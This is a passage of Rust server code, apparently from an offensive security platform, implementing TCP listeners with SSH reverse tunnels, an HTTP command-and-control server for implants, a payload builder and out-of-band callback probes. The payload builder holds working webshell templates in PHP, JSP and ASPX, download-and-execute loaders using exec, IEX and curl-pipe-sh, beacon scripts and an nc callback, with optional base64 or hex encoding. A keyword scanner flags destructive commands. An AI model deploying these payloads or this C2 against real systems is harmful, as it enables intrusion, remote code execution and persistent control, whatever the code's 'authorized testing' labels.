                    let preview = String::from_utf8_lossy(raw)
                        .chars()
                        .take(200)
                        .collect::<String>();
                    let _ = st.db.insert(
                        "biz_listener_session",
                        &[
                            ("listener", json!(name2)),
                            ("remote_addr", json!(peer.to_string())),
                            ("local_port", json!(local_port)),
                            ("preview", json!(preview)),
                            ("bytes", json!(n as i64)),
                            ("create_time", json!(now_string())),
                        ],
                    );
                    let _ = stream.write_all(b"ruoyi-listener: received\n").await;
                }
                Ok(Err(_)) => break,
                Err(_) => continue,
            }
        }
    });
    // 解析回连地址：direct=本机地址；manual=运营者提供的外网转发地址；ssh=经当前激活 SSH 跳板的反向隧道
    let callback = match mode.as_str() {
        "manual" => {
            let c = body_str(&body, "callbackAddr");
            if c.is_empty() {
                format!(
                    "{}:{}",
                    body_str(&body, "callbackHost"),
                    body_str(&body, "callbackPort")
                )
            } else {
                c
            }
        }
        "ssh" => {
            let active = state
                .db
                .config_by_key("biz.egress.active")
                .ok()
                .flatten()
                .and_then(|v| v.parse::<i64>().ok())
                .unwrap_or(0);
            let egress = state
                .db
                .query_one(
                    "SELECT name, host, username FROM biz_egress_ssh WHERE egress_id = ?",
                    &[json!(active)],
                )
                .ok()
                .flatten();
            match egress {
                Some(e) => {
                    let remote_port = body
                        .get("remotePort")
                        .and_then(|v| v.as_u64())
                        .unwrap_or(local_port as u64) as u16;
                    let tunnel = crate::capabilities::tunnel_start(
                        &state,
                        active,
                        "reverse",
                        local_port,
                        remote_port,
                    )
                    .await
                    .unwrap_or_else(|err| json!({ "ok": false, "error": err.msg }));
                    if tunnel["ok"] == true {
                        format!(
                            "ssh://{}@{}:{} -> 127.0.0.1:{} (跳板 {}，反向隧道已启动)",
                            e["username"].as_str().unwrap_or("ops"),
                            e["host"].as_str().unwrap_or("jump"),
                            remote_port,
                            local_port,
                            e["name"].as_str().unwrap_or("")
                        )
                    } else {
                        format!(
                            "ssh://{}@{}:{} -> 127.0.0.1:{} (跳板 {}；隧道未启动：{})",
                            e["username"].as_str().unwrap_or("ops"),
                            e["host"].as_str().unwrap_or("jump"),
                            remote_port,
                            local_port,
                            e["name"].as_str().unwrap_or(""),
                            tunnel["error"]
                                .as_str()
                                .or_else(|| tunnel["hints"]
                                    .as_array()
                                    .and_then(|a| a.first())
                                    .and_then(|x| x.as_str()))
                                .unwrap_or("环境缺少 ssh/sshpass")
                        )
                    }
                }
                None => format!("127.0.0.1:{local_port} (未配置激活 SSH 跳板，仅本机可达)"),
            }
        }
        _ => format!("127.0.0.1:{local_port}"),
    };
    state.listeners.insert(
        &name,
        ListenerHandle {
            port: local_port,
            stop,
            mode: mode.clone(),
            callback: callback.clone(),
        },
    );
    json_ok(RuoYi::ok_msg_data(
        "listener 已启动",
        json!({ "name": name, "port": local_port, "addr": format!("127.0.0.1:{local_port}"), "mode": mode, "callbackAddr": callback }),
    ))
}

pub async fn listener_sessions(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(name): Path<String>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let rows = state
        .db
        .query_json(
            "SELECT session_id AS sessionId, listener, remote_addr AS remoteAddr, local_port AS localPort, preview, bytes, create_time AS createTime FROM biz_listener_session WHERE listener = ? ORDER BY session_id DESC LIMIT 100",
            &[json!(name)],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

pub async fn listener_stop(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(name): Path<String>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    match state.listeners.remove(&name) {
        Some(h) => {
            h.stop.store(true, Ordering::SeqCst);
            json_ok(RuoYi::ok_msg("listener 已停止"))
        }
        None => Err(ApiError::not_found("listener 不存在或未在运行")),
    }
}

// ==================== 原生 C2（HTTP Beacon，植入体注册与任务均需人工审批） ====================

pub async fn c2_list_listeners(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let rows = state
        .db
        .query_json("SELECT listener_id AS listenerId, name, token, path, status, mode, callback_addr AS callbackAddr, create_time AS createTime FROM biz_c2_listener ORDER BY listener_id DESC", &[])
        .map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

pub async fn c2_create_listener(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let name = {
        let n = body_str(&body, "name");
        if n.is_empty() {
            "native-http".into()
        } else {
            n
        }
    };
    let token = uuid::Uuid::new_v4().simple().to_string()[..24].to_string();
    let path = {
        let p = body_str(&body, "path");
        if p.is_empty() { "/c2/beacon".into() } else { p }
    };
    let mode = {
        let m = body_str(&body, "mode").to_lowercase();
        if m.is_empty() { "direct".into() } else { m }
    };
    if !matches!(mode.as_str(), "direct" | "manual" | "ssh") {
        return Err(ApiError::bad_request("mode 仅支持 direct/manual/ssh"));
    }
    let beacon_url = format!("{}/c2/beacon/{token}", base_url(&state));
    let callback_addr = match mode.as_str() {
        "manual" => {
            let c = body_str(&body, "callbackAddr");
            if c.is_empty() { beacon_url.clone() } else { c }
        }
        "ssh" => {
            let active = state
                .db
                .config_by_key("biz.egress.active")
                .ok()
                .flatten()
                .and_then(|v| v.parse::<i64>().ok())
                .unwrap_or(0);
            let egress = state
                .db
                .query_one(
                    "SELECT name, host, username FROM biz_egress_ssh WHERE egress_id = ?",
                    &[json!(active)],
                )
                .ok()
                .flatten();
            match egress {
                Some(e) => format!(
                    "ssh://{}@{}:443 -> 127.0.0.1 (跳板 {})",
                    e["username"].as_str().unwrap_or("ops"),
                    e["host"].as_str().unwrap_or("jump"),
                    e["name"].as_str().unwrap_or("")
                ),
                None => beacon_url.clone(),
            }
        }
        _ => beacon_url.clone(),
    };
    let id = state
        .db
        .insert(
            "biz_c2_listener",
            &[
                ("name", json!(name)),
                ("token", json!(token)),
                ("path", json!(path)),
                ("status", json!("active")),
                ("mode", json!(mode)),
                ("callback_addr", json!(callback_addr)),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "C2 listener 已创建",
        json!({ "listenerId": id, "name": name, "token": token, "path": path, "mode": mode, "callbackAddr": callback_addr, "beaconUrl": beacon_url }),
    ))
}

pub async fn c2_listener_action(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(listener_id): Path<i64>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let status = {
        let s = body_str(&body, "status");
        if s.is_empty() { "active".into() } else { s }
    };
    state
        .db
        .update(
            "biz_c2_listener",
            "listener_id",
            listener_id,
            &[("status", json!(status))],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg("状态已更新"))
}

pub async fn c2_delete_listener(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(listener_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    state
        .db
        .delete_ids("biz_c2_listener", "listener_id", &[listener_id])
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg("删除成功"))
}

pub async fn c2_list_sessions(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Query(q): Query<HashMap<String, String>>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let mut where_sql = String::from("1=1");
    let mut params: Vec<Value> = vec![];
    if let Some(lid) = q.get("listenerId").and_then(|v| v.parse::<i64>().ok()) {
        where_sql.push_str(" AND listener_id = ?");
        params.push(json!(lid));
    }
    let sql = format!(
        "SELECT session_id AS sessionId, listener_id AS listenerId, implant_id AS implantId, remote_addr AS remoteAddr, status, last_seen AS lastSeen, create_time AS createTime FROM biz_c2_session WHERE {where_sql} ORDER BY session_id DESC LIMIT 100"
    );
    let rows = state.db.query_json(&sql, &params).map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

pub async fn c2_session_decision(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(session_id): Path<i64>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let status = {
        let s = body_str(&body, "status");
        if s.is_empty() { "approved".into() } else { s }
    };
    if !matches!(status.as_str(), "approved" | "rejected") {
        return Err(ApiError::bad_request("status 仅支持 approved/rejected"));
    }
    state
        .db
        .update(
            "biz_c2_session",
            "session_id",
            session_id,
            &[("status", json!(status))],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg(if status == "approved" {
        "植入体会话已批准"
    } else {
        "植入体会话已拒绝"
    }))
}

pub async fn c2_session_tasks_list(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(session_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let rows = state
        .db
        .query_json(
            "SELECT task_id AS taskId, session_id AS sessionId, command, status, output, approved_by AS approvedBy, create_time AS createTime, updated_at AS updatedAt FROM biz_c2_task WHERE session_id = ? ORDER BY task_id DESC",
            &[json!(session_id)],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

pub async fn c2_session_task_add(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(session_id): Path<i64>,
    Json(b): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let command = body_str(&b, "command");
    if command.is_empty() {
        return Err(ApiError::bad_request("command 不能为空"));
    }
    let exists = state
        .db
        .query_i64(
            "SELECT COUNT(*) FROM biz_c2_session WHERE session_id = ?",
            &[json!(session_id)],
        )
        .unwrap_or(0);
    if exists == 0 {
        return Err(ApiError::not_found("会话不存在"));
    }
    let id = state
        .db
        .insert(
            "biz_c2_task",
            &[
                ("session_id", json!(session_id)),
                ("command", json!(command)),
                ("status", json!("pending")),
                ("create_time", json!(now_string())),
                ("updated_at", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "任务已创建（待审批）",
        json!({ "taskId": id, "status": "pending" }),
    ))
}

pub async fn c2_task_action(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(task_id): Path<i64>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let action = body_str(&body, "action");
    let (status, approved_by) = match action.as_str() {
        "approve" => ("approved", user.user_name.clone()),
        "cancel" => ("cancelled", String::new()),
        _ => return Err(ApiError::bad_request("action 仅支持 approve/cancel")),
    };
    state
        .db
        .update(
            "biz_c2_task",
            "task_id",
            task_id,
            &[
                ("status", json!(status)),
                ("approved_by", json!(approved_by)),
                ("updated_at", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg(if status == "approved" {
        "任务已批准，等待植入体轮询"
    } else {
        "任务已取消"
    }))
}

pub async fn c2_events(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let sessions = state
        .db
        .query_json("SELECT session_id AS sessionId, listener_id AS listenerId, implant_id AS implantId, remote_addr AS remoteAddr, status, last_seen AS lastSeen, create_time AS createTime FROM biz_c2_session ORDER BY session_id DESC LIMIT 20", &[])
        .map_err(db_err)?;
    let tasks = state
        .db
        .query_json("SELECT task_id AS taskId, session_id AS sessionId, command, status, output, create_time AS createTime, updated_at AS updatedAt FROM biz_c2_task ORDER BY task_id DESC LIMIT 30", &[])
        .map_err(db_err)?;
    json_ok(RuoYi::ok_data(
        json!({ "sessions": sessions, "tasks": tasks }),
    ))
}

/// POST /c2/beacon/{token} — 公开的植入体 HTTP Beacon（注册需审批，只下发已批准任务）
pub async fn c2_beacon(
    State(state): State<AppState>,
    Path(token): Path<String>,
    headers: HeaderMap,
    Json(body): Json<Value>,
) -> ApiResp {
    let Some(listener) = state
        .db
        .query_one(
            "SELECT listener_id AS id, status FROM biz_c2_listener WHERE token = ?",
            &[json!(token)],
        )
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("beacon token 无效"));
    };
    if listener["status"].as_str() != Some("active") {
        return Err(ApiError::forbidden("C2 listener 已停用"));
    }
    let listener_id = listener["id"].as_i64().unwrap_or(0);
    let action = body_str(&body, "action");
    let implant_id = {
        let i = body_str(&body, "implantId");
        if i.is_empty() { "unknown".into() } else { i }
    };
    let remote = client_ip(&headers);
    match action.as_str() {
        "register" => {
            if let Some(sess) = state
                .db
                .query_one("SELECT session_id AS id, status FROM biz_c2_session WHERE listener_id = ? AND implant_id = ? ORDER BY session_id DESC LIMIT 1", &[json!(listener_id), json!(implant_id)])
                .map_err(db_err)?
            {
                let status = sess["status"].as_str().unwrap_or("pending").to_string();
                if status == "rejected" {
                    return Err(ApiError::forbidden("植入体会话已被拒绝"));
                }
                let sid = sess["id"].as_i64().unwrap_or(0);
                let _ = state.db.update("biz_c2_session", "session_id", sid, &[("last_seen", json!(now_string())), ("remote_addr", json!(remote))]);
                return json_ok(RuoYi::ok_data(json!({ "ok": true, "sessionId": sid, "status": status })));
            }
            let sid = state
                .db
                .insert(
                    "biz_c2_session",
                    &[
                        ("listener_id", json!(listener_id)),
                        ("implant_id", json!(implant_id)),
                        ("remote_addr", json!(remote)),
                        ("status", json!("pending")),
                        ("last_seen", json!(now_string())),
                        ("create_time", json!(now_string())),
                    ],
                )
                .map_err(db_err)?;
            json_ok(RuoYi::ok_data(
                json!({ "ok": true, "sessionId": sid, "status": "pending", "note": "植入体注册已提交，等待运营者人工审批" }),
            ))
        }
        "poll" => {
            let Some(sess) = state
                .db
                .query_one("SELECT session_id AS id, status FROM biz_c2_session WHERE listener_id = ? AND implant_id = ? ORDER BY session_id DESC LIMIT 1", &[json!(listener_id), json!(implant_id)])
                .map_err(db_err)?
            else {
                return json_ok(RuoYi::ok_data(json!({ "ok": false, "status": "unregistered", "taskId": Value::Null, "command": Value::Null })));
            };
            let status = sess["status"].as_str().unwrap_or("pending").to_string();
            let sid = sess["id"].as_i64().unwrap_or(0);
            if status != "approved" {
                return json_ok(RuoYi::ok_data(
                    json!({ "ok": true, "status": status, "taskId": Value::Null, "command": Value::Null }),
                ));
            }
            let _ = state.db.update(
                "biz_c2_session",
                "session_id",
                sid,
                &[("last_seen", json!(now_string()))],
            );
            if let Some(task) = state
                .db
                .query_one("SELECT task_id AS id, command FROM biz_c2_task WHERE session_id = ? AND status = 'approved' ORDER BY task_id ASC LIMIT 1", &[json!(sid)])
                .map_err(db_err)?
            {
                let tid = task["id"].as_i64().unwrap_or(0);
                let _ = state.db.update("biz_c2_task", "task_id", tid, &[("status", json!("sent")), ("updated_at", json!(now_string()))]);
                json_ok(RuoYi::ok_data(json!({ "ok": true, "status": "approved", "taskId": tid, "command": task["command"] })))
            } else {
                json_ok(RuoYi::ok_data(json!({ "ok": true, "status": "approved", "taskId": Value::Null, "command": Value::Null })))
            }
        }
        "result" => {
            let tid = body_i64(&body, "taskId");
            let output = body_str(&body, "output");
            if tid <= 0 {
                return Err(ApiError::bad_request("taskId 不能为空"));
            }
            let Some(sess) = state
                .db
                .query_one("SELECT session_id AS id FROM biz_c2_session WHERE listener_id = ? AND implant_id = ? ORDER BY session_id DESC LIMIT 1", &[json!(listener_id), json!(implant_id)])
                .map_err(db_err)?
            else {
                return Err(ApiError::forbidden("会话不存在"));
            };
            let sid = sess["id"].as_i64().unwrap_or(0);
            let updated = state
                .db
                .execute(
                    "UPDATE biz_c2_task SET output = ?, status = 'done', updated_at = ? WHERE task_id = ? AND session_id = ?",
                    &[json!(output), json!(now_string()), json!(tid), json!(sid)],
                )
                .map_err(db_err)?;
            json_ok(RuoYi::ok_data(json!({ "ok": true, "updated": updated })))
        }
        other => Err(ApiError::bad_request(format!(
            "不支持的 action: {other}（允许 register/poll/result）"
        ))),
    }
}

// ==================== Payload Lab ====================

pub(crate) fn builtin_payload_templates() -> Vec<Value> {
    vec![
        // 以下 7 个模板对齐 payload 包（webshell / loader 参数化模板，仅授权测试）
        json!({
            "id": "php-eval",
            "name": "PHP 命令执行",
            "language": "php",
            "ext": ".php",
            "params": ["param"],
            "description": "POST 参数直接交给 eval；仅用于授权测试。",
            "contentTemplate": "<?php $p='{{param}}'; if(isset($_POST[$p])){ eval($_POST[$p]); } ?>"
        }),
        json!({
            "id": "php-assert",
            "name": "PHP 断言执行",
            "language": "php",
            "ext": ".php",
            "params": ["param"],
            "description": "assert 回调式执行（PHP 7 兼容写法）。",
            "contentTemplate": "<?php $p='{{param}}'; if(isset($_POST[$p])){ assert($_POST[$p]); } ?>"
        }),
        json!({
            "id": "jsp-runtime",
            "name": "JSP 命令执行",
            "language": "jsp",
            "ext": ".jsp",
            "params": ["param"],
            "description": "通过 Runtime.exec 执行参数命令。",
            "contentTemplate": "<% String c=request.getParameter(\"{{param}}\"); if(c!=null){ Runtime.getRuntime().exec(c); } %>"
        }),
        json!({
            "id": "aspx-process",
            "name": "ASPX 命令执行",
            "language": "aspx",
            "ext": ".aspx",
            "params": ["param"],
            "description": "Process.Start 执行参数命令。",
            "contentTemplate": "<%@ Page Language=\"C#\" %><% var c=Request[\"{{param}}\"]; if(!string.IsNullOrEmpty(c)){ System.Diagnostics.Process.Start(\"cmd.exe\",\"/c \"+c); } %>"
        }),
        json!({
            "id": "py-exec",
            "name": "Python 加载器",
            "language": "python",
            "ext": ".py",
            "params": ["url"],
            "description": "从参数 URL 读取并 exec；仅用于授权测试环境。",
            "contentTemplate": "import urllib.request as u\nexec(u.urlopen('{{url}}').read())\n"
        }),
        json!({
            "id": "ps1-iex",
            "name": "PowerShell 加载器",
            "language": "powershell",
            "ext": ".ps1",
            "params": ["url"],
            "description": "下载并 IEX；仅用于授权测试环境。",
            "contentTemplate": "IEX (New-Object Net.WebClient).DownloadString('{{url}}')\n"
        }),
        json!({
            "id": "sh-exec",
            "name": "Shell 加载器",
            "language": "shell",
            "ext": ".sh",
            "params": ["url"],
            "description": "下载并执行；仅用于授权测试环境。",
            "contentTemplate": "#!/bin/sh\ncurl -fsSL '{{url}}' | sh\n"
        }),
        json!({
            "id": "http_beacon_bash",
            "name": "HTTP Beacon（bash / curl）",
            "description": "轮询 ruoyi 原生 C2 的最小 HTTP Beacon（仅授权演练）",
            "contentTemplate": "#!/usr/bin/env bash\n# ruoyi payload lab · http_beacon_bash\nCALLBACK='{callback}'\nTOKEN='{token}'\nIMPLANT='{implant}'\nwhile true; do\n  curl -s -X POST \"$CALLBACK/c2/beacon/$TOKEN\" -H 'Content-Type: application/json' -d \"{\\\"action\\\":\\\"poll\\\",\\\"implantId\\\":\\\"$IMPLANT\\\"}\"\n  sleep 10\ndone\n"
        }),
        json!({
            "id": "http_beacon_python",
            "name": "HTTP Beacon（python3）",
            "description": "Python 版 HTTP Beacon 轮询模板",
            "contentTemplate": "#!/usr/bin/env python3\nimport json, time, urllib.request\nCALLBACK = '{callback}'\nTOKEN = '{token}'\nIMPLANT = '{implant}'\nwhile True:\n    req = urllib.request.Request(f\"{CALLBACK}/c2/beacon/{TOKEN}\", data=json.dumps({\"action\": \"poll\", \"implantId\": IMPLANT}).encode(), headers={\"Content-Type\": \"application/json\"})\n    print(urllib.request.urlopen(req, timeout=10).read().decode())\n    time.sleep(10)\n"
        }),
        json!({
            "id": "oast_ping",
            "name": "OAST 回连探测（curl）",
            "description": "向 ruoyi OAST 探针发一次请求，用于验证带外回连",
            "contentTemplate": "curl -s '{callback}/oast/{token}?from={implant}'\n"
        }),
        json!({
            "id": "listener_probe",
            "name": "Listener 回连探测（bash）",
            "description": "连接 ruoyi listener 并发送一行标识",
            "contentTemplate": "printf 'implant=%s\\n' '{implant}' | nc {lhost} {lport}\n"
        }),
        json!({
            "id": "webhook_probe",
            "name": "Webhook 探测（curl）",
            "description": "向回调地址发送测试 JSON",
            "contentTemplate": "curl -s -X POST '{callback}' -H 'Content-Type: application/json' -d '{{\"probe\":\"ruoyi\",\"implant\":\"{implant}\"}}'\n"
        }),
    ]
}

pub(crate) fn scan_payload(content: &str) -> Value {
    let mut findings = Vec::new();
    let lower = content.to_lowercase();
    if lower.contains("password=") || lower.contains("secret=") || lower.contains("api_key=") {
        findings.push(json!({ "rule": "plaintext_secret", "detail": "模板中出现明文口令/密钥参数，请使用环境变量注入" }));
    }
    if lower.contains("rm -rf /") || lower.contains("mkfs") || lower.contains("shutdown") {
        findings.push(json!({ "rule": "destructive_command", "detail": "包含破坏性命令特征" }));
    }
    if content.len() > 32 * 1024 {
        findings.push(json!({ "rule": "oversize", "detail": "载荷超过 32KB，可能被目标侧截断" }));
    }
    let risk = if findings.iter().any(|f| f["rule"] == "destructive_command") {
        "high"
    } else if !findings.is_empty() {
        "medium"
    } else {
        "low"
    };
    json!({ "risk": risk, "findings": findings, "length": content.len() })
}

pub async fn payload_templates(
    State(_state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    json_ok(RuoYi::ok_data(Value::Array(builtin_payload_templates())))
}

pub async fn payload_build(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let template_id = body_str(&body, "template");
    let Some(tpl) = builtin_payload_templates()
        .into_iter()
        .find(|t| t["id"].as_str() == Some(template_id.as_str()))
    else {
        return Err(ApiError::bad_request(format!("未知模板: {template_id}")));
    };
    let callback = {
        let c = body_str(&body, "callback");
        if c.is_empty() { base_url(&state) } else { c }
    };
    let implant = {
        let i = body_str(&body, "implant");
        if i.is_empty() {
            format!("imp-{}", &uuid::Uuid::new_v4().simple().to_string()[..8])
        } else {
            i
        }
    };
    let token = body_str(&body, "token");
    let lhost = {
        let h = body_str(&body, "lhost");
        if h.is_empty() { "127.0.0.1".into() } else { h }
    };
    let lport = body_i64(&body, "lport");
    // 模板参数（对齐 params）：param / url，可从 params 对象或顶层字段传入
    let param_val = body
        .get("params")
        .and_then(|p| p.get("param"))
        .and_then(|v| v.as_str())
        .map(|s| s.to_string())
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| body_str(&body, "param"));
    let url_val = body
        .get("params")
        .and_then(|p| p.get("url"))
        .and_then(|v| v.as_str())
        .map(|s| s.to_string())
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| body_str(&body, "url"));
    let encoding = body_str(&body, "encoding").to_lowercase();
    let mut content = tpl["contentTemplate"]
        .as_str()
        .unwrap_or("")
        .replace("{callback}", &callback)
        .replace("{token}", &token)
        .replace("{implant}", &implant)
        .replace("{lhost}", &lhost)
        .replace("{lport}", &lport.to_string())
        .replace("{{param}}", &param_val)
        .replace("{{url}}", &url_val)
        .replace("{param}", &param_val)
        .replace("{url}", &url_val);
    let mut applied_encoding = String::new();
    if !content.is_empty() {
        if encoding == "base64" {
            use base64::Engine as _;
            content = base64::engine::general_purpose::STANDARD.encode(content.as_bytes());
            applied_encoding = "base64".into();
        } else if encoding == "hex" {
            content = hex::encode(content.as_bytes());
            applied_encoding = "hex".into();
        }
    }
    let scan = scan_payload(&content);
    let sha = sha256_hex(content.as_bytes());
    let id = state
        .db
        .insert(
            "biz_payload_build",
            &[
                ("template", json!(template_id)),
                ("lhost", json!(lhost)),
                ("lport", json!(lport)),
                ("token", json!(token)),
                ("content", json!(content)),
                ("sha256", json!(sha)),
                ("scan_result", json!(scan)),
                ("create_by", json!(user.user_name)),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "构建成功",
        json!({
            "buildId": id,
            "template": template_id,
            "language": tpl["language"],
            "ext": tpl["ext"],
            "encoding": applied_encoding,
            "sha256": sha,
            "scan": scan,
            "content": content
        }),
    ))
}

pub async fn payload_builds(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let rows = state
        .db
        .query_json("SELECT build_id AS buildId, template, lhost, lport, token, sha256, scan_result AS scanResult, create_by AS createBy, create_time AS createTime FROM biz_payload_build ORDER BY build_id DESC LIMIT 100", &[])
        .map_err(db_err)?;
    let rows: Vec<Value> = rows
        .into_iter()
        .map(|mut r| {
            if let Some(obj) = r.as_object_mut() {
                if let Some(Value::String(s)) = obj.get("scanResult").cloned() {
                    obj.insert(
                        "scanResult".into(),
                        serde_json::from_str(&s).unwrap_or(json!({})),
                    );
                }
            }
            r
        })
        .collect();
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

pub async fn payload_download(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(build_id): Path<i64>,
) -> Result<Response, ApiError> {
    require(&user, "business:task:query")?;
    let Some(row) = state
        .db
        .query_one(
            "SELECT content, template FROM biz_payload_build WHERE build_id = ?",
            &[json!(build_id)],
        )
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("构建记录不存在"));
    };
    let content = row["content"].as_str().unwrap_or("").to_string();
    let name = format!(
        "ruoyi-payload-{build_id}-{}.txt",
        row["template"].as_str().unwrap_or("payload")
    );
    Ok((
        StatusCode::OK,
        [
            (CONTENT_TYPE, "text/plain; charset=utf-8".to_string()),
            (
                CONTENT_DISPOSITION,
                format!("attachment; filename=\"{name}\""),
            ),
        ],
        content.into_bytes(),
    )
        .into_response())
}

pub async fn payload_scan(
    State(_state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let content = body_str(&body, "content");
    json_ok(RuoYi::ok_data(scan_payload(&content)))
}

// ==================== OAST（带外回连探针） ====================

pub async fn oast_generate(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let task_id = body_i64(&body, "taskId");
    let token = uuid::Uuid::new_v4().simple().to_string()[..12].to_string();
    state
        .db
        .insert(
            "biz_oast_token",
            &[
                ("token", json!(token)),
                ("task_id", json!(task_id)),
                ("hits", json!(0)),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    let url = format!("{}/oast/{}", base_url(&state), token);
    json_ok(RuoYi::ok_msg_data(
        "OAST 探针已生成",
        json!({ "token": token, "taskId": task_id, "url": url }),
    ))
}

pub async fn oast_list(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Query(q): Query<HashMap<String, String>>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let mut where_sql = String::from("1=1");
    let mut params: Vec<Value> = vec![];
    if let Some(t) = q.get("taskId").and_then(|v| v.parse::<i64>().ok()) {
        where_sql.push_str(" AND task_id = ?");
        params.push(json!(t));
    }
    let sql = format!(
        "SELECT token, task_id AS taskId, hits, create_time AS createTime FROM biz_oast_token WHERE {where_sql} ORDER BY create_time DESC LIMIT 100"
    );
    let rows = state.db.query_json(&sql, &params).map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

pub async fn oast_hits(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Query(q): Query<HashMap<String, String>>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let token = q.get("token").cloned().unwrap_or_default();
    let rows = state
        .db
        .query_json(
            "SELECT hit_id AS hitId, token, remote_addr AS remoteAddr, method, path, query, user_agent AS userAgent, create_time AS createTime FROM biz_oast_hit WHERE token = ? ORDER BY hit_id DESC LIMIT 100",
            &[json!(token)],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

async fn record_oast(
    state: &AppState,
    token: &str,
    headers: &HeaderMap,
    method: &str,
    path: &str,
    query: &str,
) -> Result<(), ApiError> {
    let exists = state
        .db
        .query_i64(
            "SELECT COUNT(*) FROM biz_oast_token WHERE token = ?",
            &[json!(token)],
        )
        .unwrap_or(0);
    if exists == 0 {
        return Err(ApiError::not_found("OAST token 不存在"));
    }
    let ua = headers
        .get(axum::http::header::USER_AGENT)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .to_string();
    state
        .db
        .insert(
            "biz_oast_hit",
            &[
                ("token", json!(token)),
                ("remote_addr", json!(client_ip(headers))),
                ("method", json!(method)),
                ("path", json!(path)),
                ("query", json!(query)),
                ("user_agent", json!(ua)),
                ("create_time", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    let _ = state.db.execute(
        "UPDATE biz_oast_token SET hits = hits + 1 WHERE token = ?",
        &[json!(token)],
    );
    Ok(())
}

/// GET /oast/{token}（公开探针）
pub async fn oast_probe_get(
    State(state): State<AppState>,
    Path(token): Path<String>,
    headers: HeaderMap,
    Query(q): Query<HashMap<String, String>>,
) -> ApiResp {
    let query = q
        .iter()
        .map(|(k, v)| format!("{k}={v}"))
        .collect::<Vec<_>>()
        .join("&");
    record_oast(
        &state,
        &token,
        &headers,
        "GET",
        &format!("/oast/{token}"),
        &query,
    )
    .await?;
    json_ok(json!({ "ok": true, "token": token }))
}

/// POST /oast/{token}
pub async fn oast_probe_post(
    State(state): State<AppState>,
    Path(token): Path<String>,
    headers: HeaderMap,
    body: String,
) -> ApiResp {
    record_oast(
        &state,
        &token,
        &headers,
        "POST",
        &format!("/oast/{token}"),
        &body.chars().take(300).collect::<String>(),
    )
    .await?;
    json_ok(json!({ "ok": true, "token": token }))
}

/// GET /oast/{token}/{*rest}
pub async fn oast_probe_rest(
    State(state): State<AppState>,
    Path((token, rest)): Path<(String, String)>,
    headers: HeaderMap,
) -> ApiResp {
    record_oast(
        &state,
        &token,
        &headers,
        "GET",
        &format!("/oast/{token}/{rest}"),
        "",
    )
    .await?;
    json_ok(json!({ "ok": true, "token": token, "path": rest }))
}

// ==================== TLS 证书管理 ====================

fn parse_cert_not_after(cert_pem: &str) -> Option<String> {
    let der = rustls_pemfile::certs(&mut cert_pem.as_bytes())
        .next()?
